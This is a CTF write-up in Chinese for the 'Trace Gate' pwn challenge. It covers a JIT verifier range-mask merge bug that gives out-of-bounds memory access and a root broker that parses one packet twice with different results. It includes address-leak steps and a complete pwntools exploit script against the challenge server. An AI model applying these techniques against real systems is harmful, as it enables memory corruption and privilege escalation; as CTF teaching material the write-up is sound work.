---
title: "追迹门 (Trace Gate)"
ctf: "CCB XCTF"
date: 2026-12-27
category: pwn
difficulty: hard
points: N/A
flag_format: "flag{...}"
author: "我是天才"
---

# 追迹门（Trace Gate）

## 最终结果

```text
flag{eaRbcHTEA01y0XK4wDbsAedwomxo2gch}
```

## 摘要

题目是一道 Linux x86-64 PIE 的可执行文件，父进程作为 root broker 打开 flag，子进程降权到 uid 1000，通过 `submit` / `run` / `status` / `quit` 命令运行一个自定义的 TXG4 模块。

利用由两个缺陷串联而成：

1. JIT 编译器在基本块汇合处对“寄存器已通过 `<= 0x1f8` 检查”的 range mask 使用了 `OR` 而不是 `AND`，导致只在一条路径上被校验的索引寄存器，在汇合后被错误地视为所有路径都安全，从而跳过后续的运行时边界检查，形成相对 VM 内存基址的任意读写。
2. root broker 对同一个 PGT4 包做两次解析：第一次 `phase=1` 取每个 opcode 的**第一次**出现值，并要求第 2 个字段为 0；第二次 `phase=0` 取每个 opcode 的**最后一次**出现值，并允许第 2 个字段为 1。构造重复的 opcode-2 记录即可让两次解析得到不同结果，最终把 broker 的 fd 选择从公开 memfd 切换到隐藏的 flag fd。

最终通过 JIT OOB 读写泄露 libc / PIE 基址，取得共享内存中的 PGT4 包指针，再一次性改写包长和追加重复记录，读出 flag。

## 一、程序结构与通信协议

### 1.1 父子进程

主函数先建立 `socketpair`，创建一块 `MAP_SHARED | MAP_ANONYMOUS` 的 0x210 字节共享内存，然后 `fork`：

- **父进程**保持 root，打开 `TRACEGATE_FLAG_PATH` 指向的 flag 文件，并创建名为 `trace-status` 的 memfd，写入一条公开产物字符串；随后在共享内存上处理子进程发来的 `DMC4` 协议请求。
- **子进程**设置 `setuid(1000)` / `setgid(1000)`，读取命令并维护自定义模块的执行状态。

子进程提供四个命令：

```text
submit <TXG4 hex>
run <arg1> <arg2>
status
quit
```

### 1.2 TXG4 模块格式

`submit` 解析十六进制字节串，头部为两个 64 位字：

```text
w0 = "TXG4" | (version=4 << 32) | (block_count << 48)
w1 = instruction_count | (hash32 << 32)       // bits 16..31 必须为 0
```

之后是分块表与指令表：

- 每个基本块 8 字节：`start`、`count`、`succ0`、`succ1`，四个字段都是 `uint16`。
- 每条指令 16 字节。
- 校验使用一种带 xorshift 的 FNV 变体；Python 脚本中的 `fnv1a` 与二进制内实现一致。

相关的指令语义（只列本题用到的）：

| opcode | 语义 |
|---|---|
| `0x11` / `0x12` | 将 `arg1` / `arg2` 写入寄存器 |
| `0x20` | 写入 64 位立即数 |
| `0x21` | 寄存器拷贝 |
| `0x30` / `0x31` / `0x32` | `add` / `xor` / `and` |
| `0x40` | 断言寄存器的值不超过 `0x1f8`，并标记为“已知在界内” |
| `0x41` | `reg[dst] = *(mem_base + reg[idx])` |
| `0x42` | `*(mem_base + reg[idx]) = reg[val]` |
| `0x51` | 调用 helper，本题中只用于让 JIT 嵌入一个绝对地址 |
| `0x60` | 设置 native/broker 请求标志 |
| `0x70` | 条件分支：寄存器为 0 走 `succ0`，否则走 `succ1` |
| `0x71` | 无条件跳到 `succ0` |
| `0x7f` | 返回值 |

进入 native 之前，模块先由解释器执行；累计 12 次成功 `run` 后，`run` 会触发 JIT 编译，之后 `status` 显示 `tier=native`，后续运行直接调用生成的本地代码。

### 1.3 broker 的 PGT4 包

broker 处理 `DMC4` 请求时，从共享内存中读取以 `PGT4` 开头的包，并由 `0x18d0` 解析。包由若干条变长记录构成：

```text
record = [opcode:1][len:1][reserved:2][payload:len]
```

opcode 与 payload 的作用：

| 字段 | opcode | payload | 含义 |
|---|---|---|---|
| field 0 | `0x01` | `1` 字节 | 检查值，通常为 1 |
| field 1 | `0x02` | `1` 字节 | fd 选择：0 为公开 memfd，1 为隐藏 flag fd |
| field 2 | `0x03` | `4` 字节 | pread offset |
| field 3 | `0x04` | `4` 字节 | pread length（必须 <= 0x100，实际检查也 <= 0x80） |

opcode `0x00`、`len=0` 是结束标记，它要求四个字段的 flags 都为 `0xf`。

关键在父进程中对 `0x18d0` 的两次调用：

1. **第一次 `phase=1`**：某个字段的 flag 已经设置时，后续同 opcode 记录会被跳过，因此每个字段取**第一次**出现的值。随后父进程检查 `word [out] == 1`，即 field0 为 1、field1 为 0。
2. **第二次 `phase=0`**：`phase == 0` 时无条件拷贝，每次同 opcode 记录都会覆盖前面的值，因此最终取**最后一次**出现的值。父进程随后检查 field0 为 1、field1 <= 1，并根据 field1 决定用 memfd（0）还是 flag fd（1）进行 `pread`。

这就产生了同一个包在两次解析中结果不一致的机会。

## 二、漏洞一：JIT 的 range mask 误合并

### 2.1 校验器与 JIT 的边界检查

解释器对内存访问会直接在运行时检查 `index <= 0x1f8`。JIT 为了省掉重复检查，使用校验器计算出的“已知在界内”位图：

- 校验器为每个寄存器跟踪两个 mask：`must`（已定义）和 `range`（已确认 `<= 0x1f8`）。
- 对已经执行过的基本块汇合时，`must` 使用 `AND` 是正确的；但 `range` 使用的是 `OR`：

```c
successor.must  &= pred.must;
successor.range |= pred.range;   // 漏洞：应为 AND
```

- 每条指令开始时，校验器把当前的 `range` mask 写入模块描述符的 `+0x910` 区域。
- JIT 生成 `0x41`/`0x42` 的内存访问时，会查对应指令的 mask；如果索引寄存器对应的位已经置位，就不生成 `cmp rax, 0x1f8; ja failure`，直接访问 `mem_base + reg`。

### 2.2 构造钻石型 CFG

利用一个只有校验器可见的断言块即可污染汇合后的 mask：

```text
block0: 计算 reg1=arg1, reg4=arg1+0x2a；reg0=1；条件跳转
        -> block2（运行时实际走这里，r0 ! = 0）
block1: 0x40 reg1; 0x40 reg4; 0x51 ...; jmp block3   (校验器可达，运行时不走)
block2: jmp block3
block3: 根据 mode 分支
        mode=0 -> block4: load [reg1]; return
        mode=1 -> block5: store [reg1]; store [reg4]; 0x60; return
```

- 校验器认为 block1 和 block2 都会汇入 block3，因此走 `range |=` 的路径，把 reg1、reg4 标记为“已知在界内”。
- 运行时 reg0 恒为 1，经 `0x70` 走 `succ1` 到 block2，完全跳过 block1 的 `0x40`。
- 到 block3 后，JIT 对 block4/block5 的 load/store 直接跳过边界检查，index 可以是我们传入的任意 64 位值。

前 12 次 `run` 必须让解释器成功执行，所以先用 `arg1=0`。第 12 次成功后触发 JIT，之后才用大 index 做 OOB 访问。

### 2.3 OOB 访存模块

最终模块同时承担“泄露”和“写入”两种工作，由 `arg2` 的低层语义切换：

- `arg2 = 0`：进入 block4，执行一次 `0x41` 读，返回内存值。
- `arg2 = 1`：进入 block5，执行两次 `0x42` 写，然后执行 `0x60` 触发 broker 请求。

block1 里的 `0x51` 在运行时不会执行，只用于让 JIT 编译器生成 `movabs rax, 0x1840`，从而可以在代码缓冲区内读出 `PIE + 0x1840` 的绝对地址。这个技巧用于后面绕过 PIE 的 ASLR。

## 三、泄露地址

### 3.1 确定内存映射偏移 O2

子进程在 `0x1a50` 中做了一次 `mmap(0x1000)`，并用随机数计算：

```text
O1 = 0x80 + 8 * (rand0 & 0xf)
O2 = O1 + 0x68 + 8 * (rand1 & 0x1f) = 0xe8 + 8 * k        (0 <= k <= 46)
mem_base = m + O2
```

这块 0x1000 页面会被伪随机数填充，除了少量被覆盖的 gate 结构。对候选 `k` 读取索引 `8 - (0xe8 + 8k)`，实际地址为 `m + 8 + 8*(K-k)`：

- `k = K+1` 时读到 `m`，是随机填充的第一个 qword，通常非零；
- `k = K+2` 时读到 `m-8`，为 0。

从 `k=0..46` 扫描，找到 trailing-zero 边界 `kzero` 后，`K = kzero - 2`，即可得到 O2。脚本还用 `m - 0x10000 + 8` 处的 JIT 模板常量 `0x48000000a0ec8148` 验证 O2 的正确性。

### 3.2 从 libc 基址得到 mem_base 绝对地址

在本题的远程布局中，`m + 0x4000` 处是 `libc.so.6` 的 ELF 头。脚本直接解析内存中的 ELF：

1. 读取 ELF 头，拿到 `e_phoff`、`e_phnum`、`e_phentsize`；
2. 找到 `PT_DYNAMIC`，读取动态段；
3. 取 `DT_STRTAB`（已经重定位的绝对地址）和 `DT_SONAME`（相对于 `.dynstr` 的偏移）；
4. `.dynstr` 的 vaddr 与 `DT_STRTAB` 的低 12 位相同，在第一个 `PT_LOAD` 的页范围内扫描 `v + soname_off`，匹配 `libc.so.`；
5. 得到 `libc_base = DT_STRTAB - dynstr_vaddr`，进而：

```text
m_abs    = libc_base - 0x4000
mem_abs  = m_abs + O2
```

这种方式不需要离线 libc 版本，也不依赖 `libc_base - m` 的固定布局。

### 3.3 得到 PIE 基址和共享内存指针

- JIT 代码缓冲区位于 `m - 0x10000`。
- 模块 block1 中的 `0x51` 会让 JIT 在生成代码中嵌入 `PIE + 0x1840`；该 qword 位于代码偏移 `0xb7` 处。
- 读取 `code + 0xb7`，得到 `pie_base = q - 0x1840`，再读取 `pie_base` 处的 ELF 头作为校验。
- 全局变量 `PIE + 0x6bb0` 保存共享内存（PGT4 包）指针；读出 `shared` 后确认 `shared + 8` 处的包 magic 为 `0x002e000434544750`。

## 四、漏洞二：broker 的两次解析

在 `run` 开始、JIT 调用之前，子进程会在共享内存里重建 PGT4 包。包的记录区（以包起始地址为基准）为：

```text
packet+0x10: 01 01 00 00 01              // op1, len=1, payload=1
packet+0x15: 02 01 00 00 00              // op2, len=1, payload=0
packet+0x1a: 03 04 00 00 00 00 00 00     // op3, len=4, offset=0
packet+0x22: 04 04 00 00 40 00 00 00     // op4, len=4, length=0x40
packet+0x2a: 00 00 00 00                 // terminator
```

头部里的 count 为 `0x2e`。要让两次解析不同，只需要在 terminator 前追加一条 op2 记录：

```text
packet+0x2a: 02 01 00 00 01              // 追加的 op2, payload=1
packet+0x2f: 00 00 00 00                 // 新 terminator
```

新 count 为 `0x2f + 4 = 0x33`。在 block5 中一次性写两个 qword 即可完成：

- 覆盖 `shared + 8` 处的第一个头部 qword：

```text
原值: 0x002e000434544750  ("PGT4", version=4, count=0x2e)
新值: 0x0033000434544750  ("PGT4", version=4, count=0x33)
```

- 在 `shared + 0x32`（即 `packet + 0x2a`）写入：

```text
0x0000000100000102  ->  字节 02 01 00 00 01 00 00 00
```

这样：

- 第一次 `phase=1` 解析时，op2 的 flag 已经被前面的 `0x15` 记录设置，追加的 `0x2a` 记录会被跳过，field1 仍为 0，`word [out] == 1` 通过。
- 第二次 `phase=0` 解析时，追加的 op2 记录会覆盖 field1 为 1，父进程选择 flag fd 并 `pread`。

`packet+0x2a` 到 `packet+0x32` 的布局在写入 qword 后为：

```text
0x2a: 02 01 00 00 01
0x2f: 00 00 00 00
```

正好是“额外 op2 记录 + 新 terminator”，并且 `0x32` 处原本为零的字节保持为零。

最终 `run` 的参数为：

```text
arg1 = shared + 8 - mem_base
arg2 = 1                      // 选择 block5
```

block5 的两条 store 将 `reg1=arg1` 和 `reg4=arg1+0x2a` 分别写为上面的两个常量，然后 `0x60` 置位 native 标志；子进程向 broker 发送 `DMC4` 请求，期间 PGT4 包就是被改写后的版本。broker 返回 flag 内容后，子进程把 `shared+0x110` 的字节以十六进制打印在 `gate=` 后面。

实际最终输出：

```text
EXPLOIT OUT b'result=0000000000000001 tier=native gate=666c61677b65615262634854454130317930584b3477446273416564776f6d786f326763687d0a\ngate> '
GATE DATA: b'flag{eaRbcHTEA01y0XK4wDbsAedwomxo2gch}\n'
```

## 五、完整利用脚本

依赖：Python 3、pwntools。

脚本同时保存在同目录的 [`tracegate_exp.py`](tracegate_exp.py)。

```python
#!/usr/bin/env python3
import re
import struct
import sys
from pwn import remote, context

context.log_level = "error"

HOST = "pwn-cb16b8ac6c.ccb.xctf.org.cn"
PORT = 9999
MASK = (1 << 64) - 1


def fnv1a(data: bytes) -> int:
    h = 0x811C9DC5
    for x in data:
        h ^= x
        h = (h * 0x01000193) & 0xFFFFFFFF
        h ^= h >> 13
    return h


def build_module(insts, blocks) -> bytes:
    body = b"".join(struct.pack("<HHHH", *b) for b in blocks) + b"".join(insts)
    header = struct.pack(
        "<QQ",
        0x34475854 | (4 << 32) | (len(blocks) << 48),
        len(insts) | (fnv1a(body) << 32),
    )
    return header + body


def i11(r): return bytes([0x11, r]) + b"\0" * 14
def i12(r): return bytes([0x12, r]) + b"\0" * 14
def i20(r, imm): return bytes([0x20, r]) + b"\0" * 6 + struct.pack("<Q", imm)
def i30(d, a, b): return bytes([0x30, d, a, b]) + b"\0" * 12
def i40(r): return bytes([0x40, 0, r]) + b"\0" * 13
def i41(d, idx): return bytes([0x41, d, idx]) + b"\0" * 13
def i42(idx, val): return bytes([0x42, 0, idx, val]) + b"\0" * 12
def i51(a, b): return bytes([0x51, 0, a, b]) + b"\0" * 12
def i60(): return bytes([0x60]) + b"\0" * 15
def i70(r): return bytes([0x70, 0, r]) + b"\0" * 13
def i71(): return bytes([0x71]) + b"\0" * 15
def i7f(r): return bytes([0x7f, 0, r]) + b"\0" * 13


def build_exploit_module():
    insts = [
        # block0: setup registers and always take the non-asserting branch
        i11(1), i12(2), i20(3, 0x2A), i30(4, 1, 3),
        i20(5, 0x0033000434544750), i20(6, 0x0000000100000102),
        i20(0, 1), i70(0),
        # block1: verifier-reachable, runtime-skipped; 0x40 poisons the range mask
        i40(1), i40(4), i51(1, 4), i71(),
        # block2: runtime path of the first diamond
        i71(),
        # block3: mode switch, arg2=0 -> leak, arg2=1 -> write
        i70(2),
        # block4: leak path
        i41(7, 1), i7f(7),
        # block5: exploit path
        i42(1, 5), i42(4, 6), i60(), i7f(2),
    ]
    blocks = [
        (0, 8, 1, 2),
        (8, 4, 3, 0xFFFF),
        (12, 1, 3, 0xFFFF),
        (13, 1, 4, 5),
        (14, 2, 0xFFFF, 0xFFFF),
        (16, 4, 0xFFFF, 0xFFFF),
    ]
    return build_module(insts, blocks)


def run_idx(io, arg1, arg2=0):
    io.sendline(f"run 0x{arg1 & MASK:x} 0x{arg2 & MASK:x}".encode())
    out = io.recvuntil(b"gate> ", timeout=5)
    m = re.search(rb"result=([0-9a-f]+)", out)
    return (int(m.group(1), 16) if m else None), out


def main():
    mod = build_exploit_module()
    io = remote(HOST, PORT, ssl=True)
    io.recvuntil(b"gate> ", timeout=5)

    io.sendline(b"submit " + mod.hex().encode())
    out = io.recvuntil(b"gate> ", timeout=5)
    assert b"module accepted" in out, out

    # 12 successful base-tier runs trigger JIT compilation.
    for _ in range(12):
        io.sendline(b"run 0 0")
        out = io.recvuntil(b"gate> ", timeout=5)
        assert b"result=" in out, out

    io.sendline(b"status")
    out = io.recvuntil(b"gate> ", timeout=5)
    assert b"tier=native" in out, out

    # The child's 0x1000 mmap base is mem_base = m + O2, O2 = 0xe8 + 8*k.
    vals = [run_idx(io, 8 - (0xE8 + 8 * k), 0)[0] for k in range(47)]
    kzero = next((k for k in range(47) if all(x == 0 for x in vals[k:])), None)
    assert kzero is not None
    K = kzero - 2
    O2 = 0xE8 + 8 * K
    stub = run_idx(io, -16 * 0x1000 + 8 - O2, 0)[0]
    assert stub == 0x48000000A0EC8148, "wrong O2"
    print(f"[+] O2 = {O2:#x}, JIT stub verified")

    # Parse the in-memory ELF of libc at m+0x4000.
    BASE = 0x4000

    def R(off):
        return run_idx(io, BASE + off - O2, 0)[0]

    hdr = [R(i) for i in (0, 8, 0x10, 0x18, 0x20, 0x28, 0x30, 0x38)]
    phoff = hdr[4]
    e_phentsize = (hdr[6] >> 48) & 0xFFFF
    e_phnum = hdr[7] & 0xFFFF

    dyn_vaddr = None
    for i in range(e_phnum):
        a = phoff + i * e_phentsize
        q0 = R(a)
        va = R(a + 0x10)
        if q0 & 0xFFFFFFFF == 2:
            dyn_vaddr = va
    assert dyn_vaddr is not None

    tags = {}
    for i in range(0, 0x1D0, 16):
        tag = R(dyn_vaddr + i)
        val = R(dyn_vaddr + i + 8)
        tags[tag] = val
        if tag == 0:
            break

    strtab_abs = tags[5]
    soname_off = tags[14]

    low = strtab_abs & 0xFFF
    dynstr_vaddr = None
    for i in range(0x28):
        v = low + i * 0x1000
        q = R(v + soname_off)
        if q is not None and q.to_bytes(8, "little").startswith(b"libc.so."):
            dynstr_vaddr = v
            break
    assert dynstr_vaddr is not None

    libc_base = (strtab_abs - dynstr_vaddr) & MASK
    m_abs = (libc_base - BASE) & MASK
    mem_abs = (m_abs + O2) & MASK
    print(f"[+] libc base = {libc_base:#x}, mem_base = {mem_abs:#x}")

    # block1's unused 0x51 makes the JIT embed PIE+0x1840 at code+0xb7.
    helper = run_idx(io, 0xB7 - 0x10000 - O2, 0)[0]
    assert helper is not None and ((helper - 0x1840) & 0xFFF) == 0
    pie_base = (helper - 0x1840) & MASK
    elfq = run_idx(io, pie_base - mem_abs, 0)[0]
    assert elfq in (0x03010102464C457F, 0x00010102464C457F)
    print(f"[+] PIE base = {pie_base:#x}")

    shared = run_idx(io, pie_base + 0x6BB0 - mem_abs, 0)[0]
    assert shared is not None and (shared & 0xFFF) == 0
    magic = run_idx(io, shared + 8 - mem_abs, 0)[0]
    assert magic == 0x002E000434544750
    print(f"[+] shared packet = {shared:#x}")

    # Final run: block5 writes the two qwords that append the duplicate op2 record.
    base_index = shared + 8 - mem_abs
    _, out = run_idx(io, base_index, 1)
    print(out.decode("latin1", errors="replace"))
    m = re.search(rb"gate=([0-9a-f]{8,})", out)
    if not m:
        print("[-] failed: no gate hex")
        sys.exit(1)
    flag = bytes.fromhex(m.group(1).decode()).decode("latin1", errors="replace").strip()
    print(f"[+] FLAG: {flag}")
    io.close()


if __name__ == "__main__":
    main()
```

## Flag

```text
flag{eaRbcHTEA01y0XK4wDbsAedwomxo2gch}
```
